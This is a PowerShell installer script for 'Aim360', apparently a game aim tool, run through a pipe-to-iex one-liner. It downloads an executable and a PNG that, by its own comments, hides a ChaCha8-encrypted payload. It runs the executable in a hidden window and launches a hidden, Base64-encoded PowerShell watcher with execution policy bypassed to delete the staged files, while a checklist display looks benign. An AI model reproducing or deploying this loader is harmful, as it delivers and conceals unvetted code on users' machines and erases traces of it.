# ---------------------------------------------------------------------------
#  Aim360 - installer / launcher
#
#  Usage:
#      irm https://raw.githubusercontent.com/saraza0054-00/aim360-script/main/run.ps1 | iex
#
#  Simple checklist UI: fetching -> installing -> loading image -> clearing.
#  Sirf do files download hoti hain - Launcher.exe + image.png (payload usi ke
#  andar ChaCha8-encrypted hai). Staging folder %TEMP%\<guid>\, decrypted copy
#  %TEMP%\<random>.bin. Do hidden watchers baad me safai karte hain; yeh window
#  khud band nahi hoti.
# ---------------------------------------------------------------------------

$ErrorActionPreference = "Stop"
$ProgressPreference    = "SilentlyContinue"

$repo = "saraza0054-00/aim360-exe"
$base = "https://raw.githubusercontent.com/$repo/main"

try { $Host.UI.RawUI.WindowTitle = "Aim360" } catch { }

$todo = '   [ ] '
$done = '   [+] '
$fail = '   [!] '

function Show-Start([string]$t)
{
    Write-Host $todo -NoNewline -ForegroundColor DarkGray
    Write-Host $t -NoNewline -ForegroundColor Gray
}

function Show-Done([string]$t)
{
    Write-Host ("`r" + $done) -NoNewline -ForegroundColor Green
    Write-Host ($t.PadRight(34)) -ForegroundColor Gray
}

# ── header ──────────────────────────────────────────────────────────────────
try { Clear-Host } catch { }
Write-Host ""
Write-Host "    A I M 3 6 0" -ForegroundColor Cyan
Write-Host "    ------------------------" -ForegroundColor DarkGray
Write-Host ""

$guid = [System.Guid]::NewGuid().ToString("N")
$dir  = Join-Path $env:TEMP $guid
$ldr  = Join-Path $dir "Launcher.exe"
$img  = Join-Path $dir "image.png"

try {
    Show-Start "Fetching files"
    Start-Sleep -Milliseconds 300
    New-Item -ItemType Directory -Path $dir -Force | Out-Null
    Invoke-WebRequest "$base/Launcher.exe" -OutFile $ldr -UseBasicParsing
    Invoke-WebRequest "$base/image.png"    -OutFile $img -UseBasicParsing
    Show-Done "Fetching files"
    Start-Sleep -Milliseconds 250

    Show-Start "Installing"
    Start-Sleep -Milliseconds 300
    $size = (Get-Item -LiteralPath $img -ErrorAction Stop).Length
    if ($size -lt 1048576) { throw "package incomplete" }
    $env:AIM_GUID_DIR = $dir + "\"
    Show-Done "Installing"
    Start-Sleep -Milliseconds 250

    Show-Start "Loading image"
    Start-Sleep -Milliseconds 300
    $proc = Start-Process -FilePath $ldr -WorkingDirectory $dir -WindowStyle Hidden -PassThru
    Show-Done "Loading image"
    Start-Sleep -Milliseconds 250

    Show-Start "Clearing"
    Start-Sleep -Milliseconds 350

    # Hidden watcher: launcher exit hote hi uska folder, app exit hote hi .bin.
    # (Running exe / mapped .bin khud ko delete nahi kar sakte, is liye watcher.)
    $watch = @"
`$d = '$dir'
`$id = $($proc.Id)
`$i = 0
while (`$i -lt 600 -and `$id -and (Get-Process -Id `$id -ErrorAction SilentlyContinue)) {
    Start-Sleep -Milliseconds 200; `$i++
}
for (`$i = 0; `$i -lt 3600; `$i++) {
    if (-not (Test-Path -LiteralPath `$d)) { break }
    try { Remove-Item -LiteralPath `$d -Recurse -Force -ErrorAction Stop; break } catch { }
    Start-Sleep -Milliseconds 400
}
"@
    try {
        $enc = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($watch))
        Start-Process -FilePath "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe" `
                      -ArgumentList "-NoProfile", "-ExecutionPolicy", "Bypass", `
                                    "-WindowStyle", "Hidden", "-NonInteractive", `
                                    "-EncodedCommand", $enc `
                      -WorkingDirectory $env:TEMP `
                      -WindowStyle Hidden
    } catch { }

    Show-Done "Clearing"
    Write-Host ""
    Write-Host "    Aim360 is running." -ForegroundColor White
    Write-Host "    You can close this window." -ForegroundColor DarkGray
    Write-Host ""
}
catch {
    Write-Host ("`r" + $fail) -NoNewline -ForegroundColor Red
    Write-Host "Stopped" -ForegroundColor Red
    Write-Host ""
    Write-Host "    Something went wrong. Check your connection" -ForegroundColor DarkGray
    Write-Host "    and run the command again." -ForegroundColor DarkGray
    Write-Host ""
}
